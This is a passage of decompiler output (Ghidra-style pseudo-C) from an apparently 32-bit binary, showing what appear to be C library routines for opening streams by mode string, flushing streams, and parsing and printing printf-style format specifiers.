  (*(code *)PTR_FUN_0046934c)(PTR_DAT_00468e10);
  puVar1 = PTR_FUN_00469214;
  *(int *)PTR_DAT_00469104 = *(int *)PTR_DAT_00469104 + 1;
  (*(code *)puVar1)(auStack_28,1);
  (*(code *)PTR_FUN_0046928c)();
  return uVar5;
}

// ---- FUN_0040dc10 @ 0040dc10 ----

void FUN_0040dc10(undefined4 param_1,undefined4 param_2)

{
  (*(code *)PTR_FUN_00468f2c)(param_1,param_2,0,0xffffffff);
  return;
}

// ---- FUN_0040dc30 @ 0040dc30 ----

void FUN_0040dc30(void)

{
  (*(code *)PTR_FUN_0046932c)();
  return;
}

// ---- FUN_0040dc80 @ 0040dc80 ----

undefined4 FUN_0040dc80(undefined1 *param_1,uint param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 uVar1;
  uint uVar2;
  undefined2 local_68;
  undefined1 local_66;
  undefined4 local_64;
  undefined1 *local_60;
  undefined1 *local_5c;
  undefined1 *local_58;
  undefined1 *local_54;
  undefined1 *local_50;
  undefined1 *local_4c;
  undefined4 local_48;
  undefined4 local_3c;
  undefined4 local_34;
  undefined1 auStack_30 [24];
  
  local_64 = 0xfffffffe;
  local_68 = 0xd0;
  local_34 = 1;
  local_66 = 0;
  local_3c = 0;
  (*(code *)PTR_FUN_00468f5c)(auStack_30);
  local_48 = 0;
  uVar2 = ~(uint)param_1;
  if (param_2 < ~(uint)param_1) {
    uVar2 = param_2;
  }
  local_5c = param_1 + uVar2;
  local_60 = param_1;
  local_58 = param_1;
  local_54 = param_1;
  local_50 = param_1;
  local_4c = local_5c;
  uVar1 = (*(code *)PTR_FUN_00469030)(&local_68,param_3,param_4);
  if (uVar2 != 0) {
    if (local_58 == local_5c) {
      local_58 = local_58 + -1;
    }
    *local_58 = 0;
  }
  return uVar1;
}

// ---- FUN_0040dd90 @ 0040dd90 ----

ushort * FUN_0040dd90(uint param_1,char *param_2,ushort *param_3,int param_4)

{
  char cVar1;
  ushort uVar2;
  undefined *puVar3;
  undefined *puVar4;
  int iVar5;
  undefined4 *puVar6;
  short sVar7;
  uint uVar8;
  char *pcVar9;
  uint uVar10;
  undefined4 uVar11;
  undefined1 auStack_38 [16];
  undefined1 auStack_28 [16];
  
  cVar1 = *param_2;
  if (cVar1 == 'r') {
    uVar10 = 0;
LAB_0040de40:
    pcVar9 = param_2 + 1;
    if (param_2[1] != 'b') {
      pcVar9 = param_2;
    }
    if (pcVar9[1] == '+') {
      uVar10 = (uVar10 | 1) + 1;
    }
    if (param_3 == (ushort *)0x0) {
      param_3 = (ushort *)(*(code *)PTR_FUN_00469260)(0x50);
      puVar3 = PTR_FUN_00468f5c;
      if (param_3 == (ushort *)0x0) {
        return (ushort *)0x0;
      }
      *param_3 = 0x2000;
      param_3[4] = 0;
      param_3[5] = 0;
      (*(code *)puVar3)(param_3 + 0x1c);
    }
    if (param_4 < 0) {
      if (param_4 != -1) {
        uVar10 = uVar10 | 0x2000;
      }
      iVar5 = (*(code *)PTR_FUN_00468b64)(param_1,uVar10,0x1b6);
      *(int *)(param_3 + 2) = iVar5;
      if (iVar5 < 0) goto LAB_0040de0c;
    }
    else {
      uVar8 = (uVar10 & 0x2003) + 1;
      *(int *)(param_3 + 2) = param_4;
      if (((uVar8 & param_1 + 1) != uVar8) ||
         (((uVar10 & ~param_1 & 8) != 0 &&
          (iVar5 = (*(code *)PTR_FUN_00468b6c)(param_4,4,8), iVar5 != 0)))) goto LAB_0040ddec;
      uVar10 = uVar10 | param_1 & 0x2000;
    }
    *param_3 = *param_3 & 0x2000;
    puVar3 = PTR_FUN_00468e48;
    *param_3 = (ushort)(((uVar10 & 3) + 1 ^ 3) << 4) |
               *param_3 |
               (ushort)((uVar10 & 8) != 0) << 10 | (ushort)((uVar10 & 0x2000) != 0) << 0xf;
    puVar6 = (undefined4 *)(*(code *)puVar3)();
    uVar11 = *puVar6;
    uVar2 = *param_3;
    sVar7 = (*(code *)PTR_FUN_004690d0)(*(undefined4 *)(param_3 + 2));
    *param_3 = uVar2 | sVar7 << 8;
    *puVar6 = uVar11;
    iVar5 = *(int *)(param_3 + 4);
    if (iVar5 == 0) {
      iVar5 = (*(code *)PTR_FUN_00469260)(0x1000);
      *(int *)(param_3 + 4) = iVar5;
      if (iVar5 == 0) {
        param_3[6] = 0;
        param_3[7] = 0;
      }
      else {
        *(int *)(param_3 + 6) = iVar5 + 0x1000;
        *param_3 = *param_3 | 0x4000;
      }
      iVar5 = *(int *)(param_3 + 4);
    }
    *(undefined1 *)(param_3 + 1) = 0;
    *(int *)(param_3 + 10) = iVar5;
    *(int *)(param_3 + 0xc) = iVar5;
    *(int *)(param_3 + 0xe) = iVar5;
    *(int *)(param_3 + 8) = iVar5;
    puVar3 = PTR_DAT_00469084;
    param_3[0x16] = 0;
    param_3[0x17] = 0;
    *(undefined4 *)(param_3 + 0x1a) = *(undefined4 *)puVar3;
    if ((*param_3 & 0x2000) != 0) {
      (*(code *)PTR_FUN_00468fdc)(auStack_38,PTR_FUN_00469164,PTR_DAT_00468e10);
      (*(code *)PTR_FUN_0046934c)(PTR_DAT_00468e10);
      (*(code *)PTR_FUN_00468fdc)(auStack_28,PTR_FUN_00469164,PTR_DAT_00468e8c);
      (*(code *)PTR_FUN_0046934c)(PTR_DAT_00468e8c);
      puVar4 = PTR_FUN_00469214;
      puVar3 = PTR_PTR_00469130;
      *(undefined4 *)(param_3 + 0x10) = *(undefined4 *)PTR_PTR_00469130;
      *(ushort **)puVar3 = param_3;
      (*(code *)puVar4)(auStack_28,1);
      (*(code *)PTR_FUN_00469214)(auStack_38,1);
    }
  }
  else {
    if (cVar1 == 'w') {
      uVar10 = 0x301;
      goto LAB_0040de40;
    }
    uVar10 = 0x109;
    if (cVar1 == 'a') goto LAB_0040de40;
LAB_0040ddec:
    puVar6 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
    *puVar6 = 0x16;
    if (param_3 != (ushort *)0x0) {
LAB_0040de0c:
      if ((*param_3 & 0x2000) != 0) {
        (*(code *)PTR_FUN_00468d34)(param_3);
        return (ushort *)0x0;
      }
    }
    param_3 = (ushort *)0x0;
  }
  return param_3;
}

// ---- FUN_0040e100 @ 0040e100 ----

void FUN_0040e100(void)

{
  ushort uVar1;
  undefined *puVar2;
  undefined *puVar3;
  undefined4 *puVar4;
  short sVar5;
  undefined4 uVar6;
  
  puVar2 = PTR_00468b48;
  puVar4 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
  uVar6 = *puVar4;
  uVar1 = *(ushort *)(puVar2 + -0x7848);
  sVar5 = (*(code *)PTR_FUN_004690d0)(0);
  puVar3 = PTR_FUN_004690d0;
  *(ushort *)(puVar2 + -0x7848) = uVar1 ^ (1 - sVar5) * 0x100;
  uVar1 = *(ushort *)(puVar2 + -0x77f8);
  sVar5 = (*(code *)puVar3)(1);
  *(ushort *)(puVar2 + -0x77f8) = uVar1 ^ (1 - sVar5) * 0x100;
  *puVar4 = uVar6;
  return;
}

// ---- FUN_0040e1b8 @ 0040e1b8 ----

void FUN_0040e1b8(undefined4 param_1)

{
  (*(code *)PTR_FUN_00469090)(param_1,PTR_LAB_00468b50 + 0x1490,0x18);
  return;
}

// ---- FUN_0040e1d8 @ 0040e1d8 ----

void FUN_0040e1d8(void)

{
  undefined *puVar1;
  int iVar2;
  undefined4 uVar3;
  undefined2 *puVar4;
  ushort *puVar5;
  
  (*(code *)PTR_FUN_00468f5c)(PTR_DAT_00468e8c);
  (*(code *)PTR_FUN_00468f5c)(PTR_DAT_00468e10);
  puVar4 = *(undefined2 **)PTR_PTR_00469130;
  while( true ) {
    if (puVar4 == (undefined2 *)0x0) break;
    iVar2 = (*(code *)PTR_FUN_00469144)(puVar4 + 0x1c);
    puVar1 = PTR_FUN_00468f5c;
    if (iVar2 != 0) {
      uVar3 = *(undefined4 *)(puVar4 + 4);
      *puVar4 = 0x30;
      *(undefined4 *)(puVar4 + 10) = uVar3;
      *(undefined4 *)(puVar4 + 0xc) = uVar3;
      *(undefined4 *)(puVar4 + 0xe) = uVar3;
      *(undefined4 *)(puVar4 + 8) = uVar3;
    }
    *(undefined4 *)(puVar4 + 0x1a) = 1;
    (*(code *)puVar1)(puVar4 + 0x1c);
    puVar4 = *(undefined2 **)(puVar4 + 0x10);
  }
  for (puVar5 = *(ushort **)PTR_PTR_00469130; puVar5 != (ushort *)0x0;
      puVar5 = *(ushort **)(puVar5 + 0x10)) {
    if ((*puVar5 & 0x40) != 0) {
      (*(code *)PTR_FUN_00468e9c)(puVar5);
    }
  }
  return;
}

// ---- FUN_0040e300 @ 0040e300 ----

int FUN_0040e300(int param_1)

{
  undefined *puVar1;
  int iVar2;
  int iVar3;
  
  puVar1 = PTR_FUN_00468e38;
  iVar3 = *(int *)(param_1 + 8);
  iVar2 = *(int *)(param_1 + 0x10) - iVar3;
  if (iVar2 != 0) {
    *(int *)(param_1 + 0x10) = iVar3;
    (*(code *)puVar1)(param_1,iVar3,iVar2);
  }
  return *(int *)(param_1 + 0x10) - *(int *)(param_1 + 8);
}

// ---- FUN_0040e370 @ 0040e370 ----

int FUN_0040e370(undefined4 param_1,undefined1 param_2,int param_3)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined1 local_18 [8];
  
  iVar1 = param_3;
  local_18[0] = param_2;
  do {
    iVar3 = iVar1;
    if (iVar3 == 0) break;
    iVar2 = (*(code *)PTR_FUN_00468fb8)(local_18,1,param_1);
    iVar1 = iVar3 + -1;
  } while (iVar2 == 1);
  return param_3 - iVar3;
}

// ---- FUN_0040e3f0 @ 0040e3f0 ----

int FUN_0040e3f0(undefined4 param_1,uint param_2,int param_3,undefined4 param_4)

{
  int iVar1;
  int iVar2;
  
  iVar1 = param_3;
  if ((param_2 & 0x80) != 0) {
    iVar1 = (*(code *)PTR_FUN_00468d40)(param_4);
    param_3 = param_3 - iVar1;
    if (0 < param_3) {
      iVar2 = (*(code *)(PTR_LAB_00468b60 + -0x1c90))(param_1,param_2 & 0x7f,param_3);
      if (iVar2 != param_3) {
        return iVar2;
      }
      goto LAB_0040e488;
    }
  }
  iVar2 = 0;
LAB_0040e488:
  if (iVar1 < 1) {
    iVar1 = 0;
  }
  else {
    iVar1 = (*(code *)PTR_FUN_00468fb8)(param_4,iVar1,param_1);
  }
  return iVar2 + iVar1;
}

// ---- FUN_0040e4d4 @ 0040e4d4 ----
int FUN_0040e4d4(undefined4 param_1,char *param_2,undefined4 param_3)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  char *pcVar4;
  undefined4 *puVar5;
  int iVar6;
  char cVar7;
  int **ppiVar8;
  int *piVar9;
  undefined1 *puVar10;
  uint uVar11;
  int iVar12;
  undefined1 *puVar13;
  uint uVar14;
  char cVar15;
  int *local_150;
  int local_14c [3];
  char local_140 [127];
  undefined1 uStack_c1;
  char *local_c0;
  undefined1 *local_bc;
  undefined1 *local_b8;
  uint local_b0;
  char local_a9;
  int local_a8;
  int local_a4;
  uint local_a0;
  undefined4 uStack_9c;
  int aiStack_78 [20];
  
  iVar2 = (*(code *)PTR_FUN_00469284)(&local_c0);
  if (iVar2 < 0) {
    iVar2 = (*(code *)PTR_FUN_00468d40)(local_c0);
    if (iVar2 != 0) {
      (*(code *)PTR_FUN_00468fb8)(local_c0,iVar2,param_1);
    }
    return -1;
  }
  (*(code *)PTR_FUN_00468e60)(&local_c0,param_3);
  iVar2 = 0;
  pcVar4 = param_2;
  do {
    while( true ) {
      while( true ) {
        while( true ) {
          for (; (*pcVar4 != '\0' && (*pcVar4 != '%')); pcVar4 = pcVar4 + 1) {
          }
          iVar12 = (int)pcVar4 - (int)param_2;
          if (pcVar4 != param_2) {
            if (iVar12 < 1) {
              iVar3 = 0;
            }
            else {
              iVar3 = (*(code *)PTR_FUN_00468fb8)(param_2,iVar12,param_1);
            }
            iVar2 = iVar2 + iVar12;
            if (iVar3 != iVar12) {
              return -1;
            }
          }
          if (*pcVar4 == '\0') {
            return iVar2;
          }
          param_2 = pcVar4 + 1;
          if (pcVar4[1] != '%') break;
          pcVar4 = pcVar4 + 2;
        }
        local_14c[0] = 0;
        local_c0 = param_2;
        (*(code *)PTR_FUN_00468dc8)(&local_c0);
        (*(code *)PTR_FUN_00468ee4)(&local_c0);
        iVar12 = local_a4;
        uVar11 = (uint)uStack_9c._2_1_;
        piVar9 = aiStack_78 + 2;
        if (0 < local_a8) {
          piVar9 = aiStack_78 + uVar11 * 2;
        }
        iVar3 = 0;
        while( true ) {
          ppiVar8 = &local_150 + iVar3;
          bVar1 = iVar12 <= iVar3;
          iVar3 = iVar3 + 1;
          if (bVar1) break;
          *ppiVar8 = piVar9;
          piVar9 = piVar9 + 2;
        }
        if (local_a0 != 0) break;
        (*(code *)PTR_FUN_00469004)(*local_150,local_b0 & 0xf00,iVar2 >> 0x1f,iVar2);
        param_2 = local_c0;
        pcVar4 = local_c0;
      }
      if (7 < local_a0) break;
      iVar12 = (int)(char)PTR_LAB_00468b50[local_a0 + 0x14cb];
      if (local_a0 < 6) {
        uVar14 = 6;
        if (local_a0 != 1) goto LAB_0040e738;
      }
      else {
        iVar12 = -iVar12;
LAB_0040e738:
        uVar14 = 0xb;
      }
      cVar15 = ' ';
      if ((int)local_bc < 0) {
        cVar15 = local_a9;
      }
      if (local_a0 == 1) {
        uVar11 = 0x400;
      }
      else {
        uVar11 = (&uStack_9c)[uVar11] & 0xf00;
      }
      (*(code *)PTR_FUN_00468d38)(uVar11,local_150,iVar12);
      pcVar4 = (char *)(*(code *)PTR_FUN_00469300)(&uStack_c1);
      if (5 < local_a0) {
        if (*pcVar4 == '-') {
          local_b0 = local_b0 | 2;
          pcVar4 = pcVar4 + 1;
          uVar14 = 2;
        }
        else if ((local_b0 & 2) == 0) {
          if ((local_b0 & 1) != 0) {
            uVar14 = 4;
          }
        }
        else {
          uVar14 = 0;
        }
      }
      puVar13 = &uStack_c1 + -(int)pcVar4;
      puVar10 = local_bc;
      if ((int)local_bc < 0) {
        puVar10 = (undefined1 *)0x1;
      }
      if ((local_b0 & 0x10) == 0) {
LAB_0040e874:
        cVar7 = *pcVar4;
      }
      else {
        if (local_a0 < 3) {
          uVar14 = 6;
        }
        if (local_a0 == 3) {
          uVar14 = 9;
        }
        if ((local_a0 != 4) || (puVar13 < puVar10)) goto LAB_0040e874;
        cVar7 = *pcVar4;
        puVar10 = (undefined1 *)0x1;
        if (cVar7 != '0') {
          puVar10 = (undefined1 *)((int)&local_c0 + -(int)pcVar4);
          goto LAB_0040e874;
        }
      }
      if (cVar7 == '0') {
        if (5 < uVar14) {
          uVar14 = 0xb;
        }
        if (local_a0 == 1) {
          puVar13 = (undefined1 *)0x5;
          pcVar4 = PTR_LAB_00468b50 + 0x14b0;
        }
        else {
          if (puVar10 != (undefined1 *)0x0) goto LAB_0040e8c4;
          puVar13 = (undefined1 *)0x0;
        }
      }
      else {
LAB_0040e8c4:
        if (puVar13 < puVar10) {
          iVar12 = (int)puVar10 - (int)puVar13;
          goto LAB_0040eaa4;
        }
      }
      iVar12 = 0;
LAB_0040eaa4:
      puVar10 = puVar13 + iVar12;
      if (uVar14 != 0xb) {
        puVar10 = puVar10 + (5 < uVar14) + 1;
      }
      iVar3 = 0;
      if (puVar10 < local_b8) {
        iVar3 = (int)local_b8 - (int)puVar10;
      }
      iVar2 = iVar2 + (int)(puVar10 + iVar3);
      if (cVar15 == '0') {
        iVar12 = iVar12 + iVar3;
        iVar3 = 0;
      }
      if ((local_b0 & 8) == 0) {
        iVar6 = (*(code *)(PTR_LAB_00468b60 + -0x1c90))(param_1,0x20,iVar3);
        bVar1 = iVar6 != iVar3;
        iVar3 = 0;
        if (bVar1) {
          return -1;
        }
      }
      (*(code *)PTR_FUN_004692a0)(PTR_LAB_00468b50 + uVar14 + 0x14c0,param_1);
      iVar6 = (*(code *)(PTR_LAB_00468b60 + -0x1c90))(param_1,0x30,iVar12);
      if (iVar6 != iVar12) {
        return -1;
      }
      if (local_14c[0] == 0) {
        puVar10 = (undefined1 *)0x0;
        if (puVar13 != (undefined1 *)0x0) {
          puVar10 = (undefined1 *)(*(code *)PTR_FUN_00468fb8)(pcVar4,puVar13,param_1);
        }
        if (puVar10 != puVar13) {
          return -1;
        }
      }
      else {
        local_14c[1] = 0;
        while( true ) {
          if (puVar13 == (undefined1 *)0x0) break;
          puVar10 = puVar13;
          if ((undefined1 *)0x80 < puVar13) {
            puVar10 = (undefined1 *)0x80;
          }
          iVar12 = (*(code *)PTR_FUN_004691b8)(local_140,local_14c,puVar10,local_14c + 1);
          iVar6 = 0;
          if (iVar12 != 0) {
            iVar6 = (*(code *)PTR_FUN_00468fb8)(local_140,iVar12,param_1);
          }
          puVar13 = puVar13 + -iVar6;
          if (iVar6 != iVar12) {
            return -1;
          }
        }
      }
      iVar12 = (*(code *)(PTR_LAB_00468b60 + -0x1c90))(param_1,0x20,iVar3);
      param_2 = local_c0;
      pcVar4 = local_c0;
      if (iVar12 != iVar3) {
        return -1;
      }
    }
    if (0xf < local_a0) {
      if (local_a0 < 0x12) {
        local_14c[1] = 0;
        pcVar4 = local_140;
        if (local_a0 == 0x11) {
          local_14c[0] = *local_150;
          if (local_14c[0] == 0) {
LAB_0040ea8c:
            puVar13 = (undefined1 *)0x6;
            pcVar4 = PTR_LAB_00468b50 + 0x14b8;
          }
          else {
            puVar13 = local_bc;
            if ((int)local_bc < 0) {
              puVar13 = (undefined1 *)0xffffffff;
            }
            puVar13 = (undefined1 *)
                      (*(code *)PTR_FUN_004691b8)(local_14c,local_14c,puVar13,local_14c + 1);
            pcVar4 = (char *)0x0;
            if (puVar13 == (undefined1 *)0xffffffff) {
              return -1;
            }
          }
          goto LAB_0040ea9c;
        }
        puVar13 = (undefined1 *)(*(code *)PTR_FUN_00469210)(pcVar4,*local_150,local_14c + 1);
        if (puVar13 == (undefined1 *)0xffffffff) {
          return -1;
        }
        uVar14 = 0xb;
        iVar12 = 0;
        cVar15 = ' ';
        pcVar4[(int)puVar13] = '\0';
      }
      else {
        if (local_a0 < 0x14) {
          puVar13 = (undefined1 *)0x1;
          if (local_a0 != 0x13) {
            pcVar4 = local_140;
            iVar12 = 0;
            uVar14 = 0xb;
            cVar15 = ' ';
            local_140[0] = (char)*local_150;
            local_140[1] = 0;
            goto LAB_0040eaa4;
          }
          pcVar4 = (char *)*local_150;
          if (pcVar4 == (char *)0x0) goto LAB_0040ea8c;
        }
        else {
          if (local_a0 != 0x14) {
            return -1;
          }
          puVar5 = (undefined4 *)(*(code *)PTR_FUN_00468e48)();
          pcVar4 = (char *)(*(code *)PTR_FUN_004693bc)(*puVar5,local_140,0x80);
        }
        puVar13 = local_bc;
        if ((int)local_bc < 0) {
          puVar13 = (undefined1 *)0xffffffff;
        }
        puVar13 = (undefined1 *)(*(code *)PTR_FUN_00468d78)(pcVar4,puVar13);
LAB_0040ea9c:
        iVar12 = 0;
        uVar14 = 0xb;
        cVar15 = ' ';
      }
      goto LAB_0040eaa4;
    }
    iVar12 = (*(code *)PTR_FUN_00468e4c)
                       (param_1,piVar9,*local_150,local_150[1],&local_bc,PTR_LAB_00468b60 + -0x1c10)
    ;
    iVar2 = iVar2 + iVar12;
    param_2 = local_c0;
    pcVar4 = local_c0;
    if (iVar12 < 0) {
      return -1;
    }
  } while( true );
}

// ---- FUN_0040ec80 @ 0040ec80 ----

undefined4 FUN_0040ec80(undefined4 *param_1,char *param_2)

{
  undefined *puVar1;
  undefined4 *puVar2;
  int iVar3;
  char *pcVar4;
  
  (*(code *)PTR_FUN_00469208)(param_1,0,0x98);
  param_1[6] = param_1[6] + -1;
  *param_1 = param_2;
  puVar2 = param_1 + 10;
  iVar3 = 9;
  do {
    iVar3 = iVar3 + -1;
    *puVar2 = 8;
    puVar2 = puVar2 + 1;
    pcVar4 = param_2;
  } while (iVar3 != 0);
  while( true ) {
    while( true ) {
      puVar1 = PTR_FUN_00468dc8;
      if (*pcVar4 == '\0') {
        *param_1 = param_2;
        return 0;
      }
      if ((*pcVar4 == '%') && (pcVar4 = pcVar4 + 1, *pcVar4 != '%')) break;
      pcVar4 = pcVar4 + 1;
    }
    *param_1 = pcVar4;
    iVar3 = (*(code *)puVar1)(param_1);
    if (iVar3 < 0) break;
    pcVar4 = (char *)*param_1;
  }
  return 0xffffffff;
}

// ---- FUN_0040ed60 @ 0040ed60 ----

void FUN_0040ed60(int param_1,undefined4 param_2)

{
  undefined *puVar1;
  int iVar2;
  
  puVar1 = PTR_FUN_00468ee4;
  iVar2 = *(int *)(param_1 + 0x18);
  *(undefined4 *)(param_1 + 0x4c) = param_2;
  if (0 < iVar2) {
    *(int *)(param_1 + 0x1c) = iVar2;
    *(undefined4 *)(param_1 + 0x18) = 0;
    *(undefined4 *)(param_1 + 4) = 0;
    *(undefined4 *)(param_1 + 8) = 0;
    (*(code *)puVar1)();
    *(int *)(param_1 + 0x18) = iVar2;
  }
  return;
}

// ---- FUN_0040edd0 @ 0040edd0 ----

void FUN_0040edd0(int param_1)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  int iVar3;
  undefined4 *puVar4;
  int iVar5;
  
  puVar4 = (undefined4 *)(param_1 + 0x50);
  if (*(int *)(param_1 + 0x18) == 0) {
    if (*(int *)(param_1 + 8) == -0x80000000) {
      puVar1 = *(undefined4 **)(param_1 + 0x4c);
      *(undefined4 **)(param_1 + 0x4c) = puVar1 + 1;
      uVar2 = *puVar1;
      *(undefined4 *)(param_1 + 8) = uVar2;
      *(undefined4 *)(param_1 + 0x50) = uVar2;
    }
    if (*(int *)(param_1 + 4) == -0x80000000) {
      puVar1 = *(undefined4 **)(param_1 + 0x4c);
      *(undefined4 **)(param_1 + 0x4c) = puVar1 + 1;
      uVar2 = *puVar1;
      *(undefined4 *)(param_1 + 4) = uVar2;
      *(undefined4 *)(param_1 + 0x50) = uVar2;
    }
    for (iVar5 = 0; iVar5 < *(int *)(param_1 + 0x1c); iVar5 = iVar5 + 1) {
      iVar3 = *(int *)(iVar5 * 4 + param_1 + 0x28);
      if (iVar3 != 8) {
        puVar1 = *(undefined4 **)(param_1 + 0x4c);
        if (iVar3 < 9) {
          if (((iVar3 == 2) || (iVar3 < 3)) || (iVar3 != 7)) goto LAB_0040ef28;
LAB_0040eef0:
          puVar1 = (undefined4 *)(*(int *)(param_1 + 0x4c) + 7U & 0xfffffff8);
          *(undefined4 **)(param_1 + 0x4c) = puVar1 + 2;
          uVar2 = *puVar1;
          puVar4[1] = puVar1[1];
          *puVar4 = uVar2;
        }
        else {
          if ((iVar3 == 0x400) || (iVar3 < 0x401)) {
LAB_0040ef28:
            *(undefined4 **)(param_1 + 0x4c) = puVar1 + 1;
            uVar2 = *puVar1;
          }
          else {
            if (iVar3 != 0x800) {
              if (iVar3 == 0x807) goto LAB_0040eef0;
              goto LAB_0040ef28;
            }
            puVar1 = (undefined4 *)((int)puVar1 + 7U & 0xfffffff8);
            *(undefined4 **)(param_1 + 0x4c) = puVar1 + 2;
            uVar2 = *puVar1;
            puVar4[1] = puVar1[1];
          }
          *puVar4 = uVar2;
        }
        puVar4 = puVar4 + 2;
      }
    }
  }
  else {
    if (*(int *)(param_1 + 8) == -0x80000000) {
      *(undefined4 *)(param_1 + 8) = puVar4[(uint)*(byte *)(param_1 + 0x24) * 2 + -2];
    }
    if (*(int *)(param_1 + 4) == -0x80000000) {
      *(undefined4 *)(param_1 + 4) = puVar4[(uint)*(byte *)(param_1 + 0x25) * 2 + -2];
    }
  }
  if (*(int *)(param_1 + 8) < 0) {
    *(undefined4 *)(param_1 + 0x14) = 0x20;
    *(int *)(param_1 + 8) = -*(int *)(param_1 + 8);
    *(uint *)(param_1 + 0x10) = *(uint *)(param_1 + 0x10) & 0xfffffffe | 8;
  }
  return;
}

// ---- FUN_0040eff0 @ 0040eff0 ----

undefined1 FUN_0040eff0(int param_1)

{
  short *psVar1;
  short *psVar2;
  
  psVar1 = (short *)(PTR_LAB_00468b50 + 0x1556);
  do {
    psVar2 = psVar1;
    if (*psVar2 == param_1) break;
    psVar1 = psVar2 + -1;
  } while (PTR_LAB_00468b50 + 0x1540 < psVar2);
  return PTR_LAB_00468b50[((int)psVar2 - (int)(PTR_LAB_00468b50 + 0x1540) >> 1) + 0x1558];
}

// ---- FUN_0040f05c @ 0040f05c ----

int FUN_0040f05c(int *param_1)

{
  bool bVar1;
  undefined *puVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  char cVar6;
  char *pcVar7;
  char *pcVar8;
  uint uVar9;
  char *pcVar10;
  int iVar11;
  uint uVar12;
  uint uVar13;
  undefined *puVar14;
  uint uVar15;
  char *pcVar16;
  code *pcVar17;
  uint uVar18;
  uint local_60 [6];
  char local_48 [32];
  
  puVar2 = PTR_LAB_00468b50;
  local_60[1] = 8;
  local_60[3] = 0;
  local_60[4] = 0;
  local_60[0] = 8;
  uVar12 = param_1[4] & 0x80;
  uVar18 = param_1[6];
  if (uVar12 == 0) {
    pcVar8 = (char *)*param_1;
  }
  else {
    iVar3 = *param_1;
    uVar15 = 0;
    iVar11 = 0;
    do {
      cVar6 = (char)*(undefined4 *)(iVar3 + iVar11 + -4);
      local_48[uVar15] = cVar6;
      uVar15 = uVar15 + 1;
      if ((int)cVar6 != *(int *)(iVar3 + iVar11 + -4)) {
        return -1;
      }
    } while ((cVar6 != 0) && (iVar11 = uVar15 * 4, uVar15 < 0x20));
    local_48[0x1f] = 0;
    pcVar8 = local_48 + 1;
  }
  uVar13 = 0;
  uVar15 = 0;
LAB_0040f15c:
  pcVar7 = pcVar8;
  pcVar16 = pcVar7;
  if (*pcVar7 == '*') {
    *(undefined4 *)((int)local_60 + (uVar13 & 4)) = 0;
    pcVar16 = pcVar7 + 1;
  }
  uVar9 = 0;
  while( true ) {
    iVar11 = (int)*pcVar16;
    if ((*(ushort *)(iVar11 * 2 + *(int *)PTR_PTR_004693cc) & 8) == 0) break;
    if ((int)uVar9 < 0xfff) {
      uVar9 = (uVar9 * 10 + iVar11) - 0x30;
    }
    pcVar16 = pcVar16 + 1;
  }
  if (pcVar7[-1] == '%') {
    if ((iVar11 == 0x24) && (0 < (int)uVar9)) {
      if (uVar18 == 0) {
        return -1;
      }
      local_60[5] = uVar9;
      pcVar8 = pcVar16 + 1;
      if ((int)uVar18 < (int)uVar9) {
        uVar18 = uVar9;
      }
LAB_0040f240:
      do {
        pcVar7 = PTR_LAB_00468b50 + 0x1538;
        uVar9 = 1;
        while (cVar6 = *pcVar7, pcVar7 = pcVar7 + 1, *pcVar8 != cVar6) {
          uVar9 = uVar9 << 1;
          if (*pcVar7 == '\0') {
            uVar12 = uVar12 & ~((int)(uVar12 & 10) >> 1);
            if (pcVar8[-1] != '%') goto LAB_0040f15c;
            uVar9 = 0;
            pcVar16 = pcVar8;
            goto LAB_0040f29c;
          }
        }
        uVar12 = uVar12 | uVar9;
        pcVar8 = pcVar8 + 1;
      } while( true );
    }
    if ((int)uVar18 < 1) {
      uVar18 = 0;
      pcVar8 = pcVar7;
      if ((pcVar16 <= pcVar7) || (*pcVar7 == '0')) goto LAB_0040f240;
    }
    else if (iVar11 != 0x6d) {
      return -1;
    }
  }
LAB_0040f29c:
  if (*pcVar7 == '*') {
    if (uVar18 == 0) {
      if (pcVar7 + 1 != pcVar16) {
        return -1;
      }
    }
    else {
      if (*pcVar16 != '$') {
        return -1;
      }
      if ((int)uVar9 < 1) {
        return -1;
      }
      pcVar16 = pcVar16 + 1;
      *(uint *)((int)local_60 + (uVar13 & 4) + 0xc) = uVar9;
    }
    uVar9 = 0x80000000;
  }
  if (uVar13 != 0) goto LAB_0040f310;
  uVar15 = uVar9;
  if (*pcVar16 == '.') {
    uVar13 = 0xffffffff;
    pcVar8 = pcVar16 + 1;
    goto LAB_0040f15c;
  }
  uVar9 = 0xffffffff;
LAB_0040f310:
  pcVar8 = PTR_LAB_00468b50 + 0x14e0;
  cVar6 = *pcVar8;
  do {
    if (*pcVar16 == cVar6) {
      pcVar16 = pcVar16 + 1;
      break;
    }
    pcVar8 = pcVar8 + 1;
    cVar6 = *pcVar8;
  } while (cVar6 != '\0');
  if (((int)pcVar8 - (int)(PTR_LAB_00468b50 + 0x14e0) < 2) && (*pcVar16 == *pcVar8)) {
    pcVar8 = pcVar8 + 9;
    pcVar16 = pcVar16 + 1;
  }
  uVar13 = (int)pcVar8[9] << 8;
  if (*pcVar16 == '\0') {
    return -1;
  }
  pcVar7 = PTR_LAB_00468b50 + 0x1520;
  puVar14 = PTR_LAB_00468b50 + 0x1514;
  cVar6 = *pcVar7;
  pcVar8 = pcVar7;
  while (pcVar10 = pcVar8 + 1, cVar6 != *pcVar16) {
    cVar6 = *pcVar10;
    pcVar8 = pcVar10;
    if (cVar6 == '\0') goto LAB_0040f440;
  }
  iVar11 = (int)pcVar8 - (int)pcVar7;
  if ((0x11 < iVar11) && ((uVar13 & 0x400) != 0)) {
    iVar11 = iVar11 + -2;
  }
  param_1[8] = iVar11;
  pcVar8 = puVar2 + 0x1513;
  do {
    pcVar8 = pcVar8 + 1;
    pcVar10 = puVar2 + 0x1520;
  } while (*pcVar8 < iVar11);
  iVar11 = ((int)pcVar8 - (int)puVar14) * 2;
  local_60[2] = (uVar13 | (int)*(short *)(PTR_LAB_00468b50 + iVar11 + 0x1504)) &
                (int)*(short *)(PTR_LAB_00468b50 + iVar11 + 0x14f4);
LAB_0040f440:
  param_1[3] = (int)*pcVar16;
  param_1[1] = uVar9;
  param_1[2] = uVar15;
  if ((uVar12 & 4) == 0) {
    iVar11 = 0x20;
  }
  else {
    iVar11 = 0x30;
  }
  param_1[5] = iVar11;
  param_1[4] = uVar12 & 0xfffffffb | uVar13 & 0xf00;
  param_1[7] = 1;
  if (*pcVar10 == '\0') {
